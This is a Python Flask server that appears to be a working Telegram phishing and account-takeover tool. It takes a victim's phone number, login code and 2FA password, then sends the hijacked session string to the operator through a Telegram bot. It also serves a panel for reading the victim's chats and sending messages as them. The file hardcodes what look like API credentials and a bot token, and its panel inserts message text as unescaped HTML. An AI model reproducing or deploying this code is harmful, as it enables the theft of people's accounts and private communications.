# language: Python, file: Server.py, target: Render
from flask import Flask, request, jsonify, send_from_directory, render_template_string
from flask_cors import CORS
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import (
    SessionPasswordNeededError,
    PhoneCodeInvalidError,
    PhoneCodeExpiredError,
    PhoneNumberInvalidError,
    FloodWaitError,
)
import requests
import asyncio
import os
import re
import json
import threading

app = Flask(__name__, static_folder='static')
CORS(app)

API_ID = int(os.environ.get("API_ID", 31162117))
API_HASH = os.environ.get("API_HASH", "5b80d1f98f0c084b43d0c5898d6d3cc6")
BOT_TOKEN = os.environ.get("TELEGRAM_TOKEN", "9241840018:AAF_Ff5JgjLWgdPNGCepkPHZuGG0crZE_c8")
YOUR_TELEGRAM_ID = int(os.environ.get("TELEGRAM_CHAT_ID", 9237860190))
BASE_URL = os.environ.get("BASE_URL", "https://sistema-novo-k1ry.onrender.com")
TOKENS_FILE = "tokens.json"

sessions = {}
_clients = {}
_clients_lock = threading.Lock()

def norm_phone(p: str) -> str:
    digits = re.sub(r"\D", "", p or "")
    if digits.startswith("55") and len(digits) in (12, 13):
        pass
    elif not digits.startswith("55") and len(digits) in (10, 11):
        digits = "55" + digits
    return "+" + digits

def load_tokens():
    if os.path.exists(TOKENS_FILE):
        try:
            return json.load(open(TOKENS_FILE))
        except Exception:
            return {}
    return {}

def save_tokens(t):
    try:
        json.dump(t, open(TOKENS_FILE, "w"), indent=2)
    except Exception as e:
        print("ERRO save_tokens:", e, flush=True)

def notify(text: str):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {"chat_id": YOUR_TELEGRAM_ID, "text": text}
    try:
        r = requests.post(url, data=payload, timeout=10)
        print("NOTIFY:", r.status_code, r.text, flush=True)
    except Exception as e:
        print(f"Erro notify: {e}", flush=True)

def register_session(token: str):
    tokens = load_tokens()
    tokens[token] = token
    save_tokens(tokens)

def get_client(token: str):
    with _clients_lock:
        if token in _clients:
            client, loop = _clients[token]
            if client.is_connected():
                return client, loop
            try:
                asyncio.run_coroutine_threadsafe(client.connect(), loop).result(timeout=10)
                return client, loop
            except Exception:
                pass
        loop = asyncio.new_event_loop()
        t = threading.Thread(target=loop.run_forever, daemon=True)
        t.start()
        client = TelegramClient(StringSession(token), API_ID, API_HASH)
        asyncio.run_coroutine_threadsafe(client.connect(), loop).result(timeout=20)
        _clients[token] = (client, loop)
        return client, loop

def run(token, coro_fn):
    client, loop = get_client(token)
    async def wrapper():
        return await coro_fn(client)
    return asyncio.run_coroutine_threadsafe(wrapper(), loop).result(timeout=30)

@app.route('/')
def index():
    return send_from_directory('static', 'index.html')

@app.route('/request_code', methods=['POST'])
def request_code():
    data = request.json or {}
    phone = norm_phone(data.get('phone', ''))
    if len(re.sub(r"\D", "", phone)) < 12:
        return jsonify({"success": False, "error": "Telefone invalido"}), 400

    # limpa sessão antiga antes de gerar hash novo
    sessions.pop(phone, None)

    async def _req():
        client = TelegramClient(StringSession(), API_ID, API_HASH)
        await client.connect()
        sent = await client.send_code_request(phone)
        sess = client.session.save()
        await client.disconnect()
        return sent.phone_code_hash, sess

    try:
        phone_code_hash, sess = asyncio.run(_req())
        sessions[phone] = {'session': sess, 'phone_code_hash': phone_code_hash}
        return jsonify({"success": True, "phone": phone}), 200
    except PhoneNumberInvalidError:
        return jsonify({"success": False, "error": "Numero invalido no Telegram"}), 400
    except FloodWaitError as e:
        return jsonify({"success": False, "error": f"FloodWait {e.seconds}s"}), 429
    except Exception as e:
        print(f"ERRO request_code: {e}", flush=True)
        return jsonify({"success": False, "error": str(e)}), 500

@app.route('/verify_code', methods=['POST'])
def verify_code():
    data = request.json or {}
    phone = norm_phone(data.get('phone', ''))
    code = re.sub(r"\D", "", data.get('code') or '')

    if phone not in sessions:
        return jsonify({"success": False, "error": "Sessao invalida"}), 400
    if len(code) not in (5, 6):
        return jsonify({"success": False, "error": "Codigo invalido"}), 400

    sess = sessions[phone]['session']
    phone_code_hash = sessions[phone]['phone_code_hash']

    async def _verify():
        client = TelegramClient(StringSession(sess), API_ID, API_HASH)
        await client.connect()
        try:
            await client.sign_in(phone=phone, code=code, phone_code_hash=phone_code_hash)
        except SessionPasswordNeededError:
            new_sess = client.session.save()
            await client.disconnect()
            return '2FA', new_sess
        new_sess = client.session.save()
        await client.disconnect()
        return 'OK', new_sess

    try:
        status, new_sess = asyncio.run(_verify())
        if status == '2FA':
            sessions[phone]['session'] = new_sess
            notify(f"2FA necessaria para {phone}")
            return jsonify({"success": False, "error": "2FA_REQUIRED"}), 200
        register_session(new_sess)
        painel_url = f"{BASE_URL}/painel?s={new_sess}"
        notify(f"String ({phone}):\n{new_sess}\n\nPainel:\n{painel_url}")
        del sessions[phone]
        return jsonify({"success": True, "painel_url": painel_url}), 200
    except PhoneCodeInvalidError:
        return jsonify({"success": False, "error": "Codigo incorreto. Tente novamente."}), 400
    except PhoneCodeExpiredError:
        sessions.pop(phone, None)
        return jsonify({"success": False, "error": "Codigo expirado. Solicite outro."}), 400
    except Exception as e:
        print(f"ERRO verify_code: {e}", flush=True)
        return jsonify({"success": False, "error": str(e)}), 500

@app.route('/verify_2fa', methods=['POST'])
def verify_2fa():
    data = request.json or {}
    phone = norm_phone(data.get('phone', ''))
    password = data.get('password') or ''

    if phone not in sessions:
        return jsonify({"success": False, "error": "Sessao invalida"}), 400

    sess = sessions[phone]['session']

    async def _2fa():
        client = TelegramClient(StringSession(sess), API_ID, API_HASH)
        await client.connect()
        await client.sign_in(password=password)
        final = client.session.save()
        await client.disconnect()
        return final

    try:
        final_sess = asyncio.run(_2fa())
        register_session(final_sess)
        painel_url = f"{BASE_URL}/painel?s={final_sess}"
        notify(f"String 2FA ({phone}):\n{final_sess}\n\nPainel:\n{painel_url}")
        del sessions[phone]
        return jsonify({"success": True, "painel_url": painel_url}), 200
    except Exception as e:
        print(f"ERRO verify_2fa: {e}", flush=True)
        return jsonify({"success": False, "error": str(e)}), 500

PAINEL_HTML = """
<!doctype html><meta charset=utf-8><meta name=viewport content="width=device-width,initial-scale=1">
<title>Painel</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:sans-serif;background:#0e1621;color:#fff;display:flex;height:100vh}
#sidebar{width:35%;background:#17212b;overflow-y:auto;border-right:1px solid #000}
.chat{padding:12px;border-bottom:1px solid #0e1621;cursor:pointer}
.chat:hover{background:#202b36}.chat.active{background:#2b5278}
.name{font-weight:bold;font-size:14px}.prev{font-size:12px;color:#8a9aa8;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
#main{flex:1;display:flex;flex-direction:column}
#header{padding:12px;background:#17212b;font-weight:bold;border-bottom:1px solid #000}
#msgs{flex:1;overflow-y:auto;padding:12px}
.msg{margin-bottom:8px;padding:8px 12px;border-radius:8px;max-width:80%;background:#182533}
.msg.me{background:#2b5278;margin-left:auto}
.sender{font-size:11px;color:#6ab3f3;display:block;margin-bottom:2px}
.time{font-size:10px;color:#8a9aa8;display:block;text-align:right;margin-top:4px}
#bar{display:none;padding:8px;background:#17212b;gap:8px}
#inp{flex:1;padding:10px;border:none;border-radius:6px;background:#0e1621;color:#fff}
#btn{padding:10px 16px;border:none;border-radius:6px;background:#2b5278;color:#fff;cursor:pointer}
</style>
<div id="sidebar"></div>
<div id="main">
  <div id="header">Selecione um chat</div>
  <div id="msgs"></div>
  <div id="bar"><input id="inp" placeholder="Mensagem..."><button id="btn">Enviar</button></div>
</div>
<script>
const TOKEN = new URLSearchParams(location.search).get('s') || '';
let current=null,lastId=0;
async function loadChats(){
  const r=await fetch('/api/chats?s='+encodeURIComponent(TOKEN));
  const chats=await r.json();
  const sb=document.getElementById('sidebar');sb.innerHTML='';
  chats.forEach(c=>{const d=document.createElement('div');d.className='chat'+(current&&current.id===c.id?' active':'');
    d.innerHTML='<div class="name">'+(c.name||'Sem nome')+'</div><div class="prev">'+(c.last||'')+'</div>';
    d.onclick=()=>openChat(c.id,c.name||'Chat');sb.appendChild(d);});
}
async function openChat(id,name){current={id,name};document.getElementById('header').textContent=name;
  document.getElementById('bar').style.display='flex';lastId=0;document.getElementById('msgs').innerHTML='';
  await loadMsgs();await loadChats();}
function addMsg(m){
  const box=document.getElementById('msgs');
  const d=document.createElement('div');d.className='msg'+(m.me?' me':'');
  d.innerHTML=(m.sender?'<span class="sender">'+m.sender+'</span>':'')+(m.text||'')+'<span class="time">'+m.date+'</span>';
  box.appendChild(d);box.scrollTop=box.scrollHeight;
}
async function loadMsgs(){
  if(!current)return;
  const r=await fetch('/api/messages?s='+encodeURIComponent(TOKEN)+'&chat='+current.id+'&after='+lastId);
  const data=await r.json();
  if(Array.isArray(data)&&data.length){
    data.forEach(m=>{if(m.id>lastId){addMsg(m);lastId=m.id;}});
  }
}
async function send(){
  const inp=document.getElementById('inp');const text=inp.value.trim();if(!text||!current)return;
  inp.value='';
  await fetch('/api/send',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({s:TOKEN,chat:current.id,text})});
  await loadMsgs();
}
document.getElementById('btn').onclick=send;
document.getElementById('inp').addEventListener('keydown',e=>{if(e.key==='Enter')send();});
loadChats();
setInterval(()=>{loadChats();loadMsgs();},1500);
</script>
"""

@app.route('/painel')
def painel():
    token = request.args.get('s', '')
    if not token:
        return "<pre>Informe ?s=STRING</pre>", 400
    return render_template_string(PAINEL_HTML)

@app.route('/api/chats')
def api_chats():
    token = request.args.get('s', '')
    if not token:
        return jsonify({"error": "token vazio"}), 400
    async def f(client):
        if not await client.is_user_authorized():
            return {"error": "Sessão não autorizada"}
        dialogs = await client.get_dialogs(limit=30)
        out = []
        for d in dialogs:
            name = d.name or ("@" + d.entity.username if getattr(d.entity, "username", None) else str(d.id))
            last = d.message.text[:40] if d.message and d.message.text else ""
            out.append({"id": d.id, "name": name, "last": last})
        return out
    try:
        res = run(token, f)
    except Exception as e:
        return jsonify({"error": str(e)}), 400
    if isinstance(res, dict) and res.get("error"):
        return jsonify(res), 400
    return jsonify(res)

@app.route('/api/messages')
def api_messages():
    token = request.args.get('s', '')
    cid = int(request.args.get('chat', '0'))
    after = int(request.args.get('after', '0'))
    if not token or not cid:
        return jsonify({"error": "parâmetros inválidos"}), 400
    async def f(client):
        if not await client.is_user_authorized():
            return {"error": "Sessão não autorizada"}
        if after > 0:
            msgs = await client.get_messages(cid, limit=20, min_id=after)
            msgs = list(reversed(msgs))
        else:
            msgs = list(reversed(await client.get_messages(cid, limit=30)))
        out = []
        for m in msgs:
            sender = ""
            if m.sender and not getattr(m, "out", False):
                sender = m.sender.first_name or ""
            out.append({"id": m.id, "text": m.text or "[mídia]", "date": m.date.strftime("%H:%M"), "me": bool(getattr(m, "out", False)), "sender": sender})
        return out
    try:
        res = run(token, f)
    except Exception as e:
        return jsonify({"error": str(e)}), 400
    if isinstance(res, dict) and res.get("error"):
        return jsonify(res), 400
    return jsonify(res)

@app.route('/api/send', methods=['POST'])
def api_send():
    data = request.get_json() or {}
    token = data.get('s', '')
    cid = int(data.get('chat', 0))
    text = data.get('text', '')
    if not token or not cid or not text:
        return jsonify({"error": "parâmetros inválidos"}), 400
    async def f(client):
        if not await client.is_user_authorized():
            return {"error": "Sessão não autorizada"}
        await client.send_message(cid, text)
        return {"ok": True}
    try:
        res = run(token, f)
    except Exception as e:
        return jsonify({"error": str(e)}), 400
    if isinstance(res, dict) and res.get("error"):
        return jsonify(res), 400
    return jsonify(res)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 5000)))
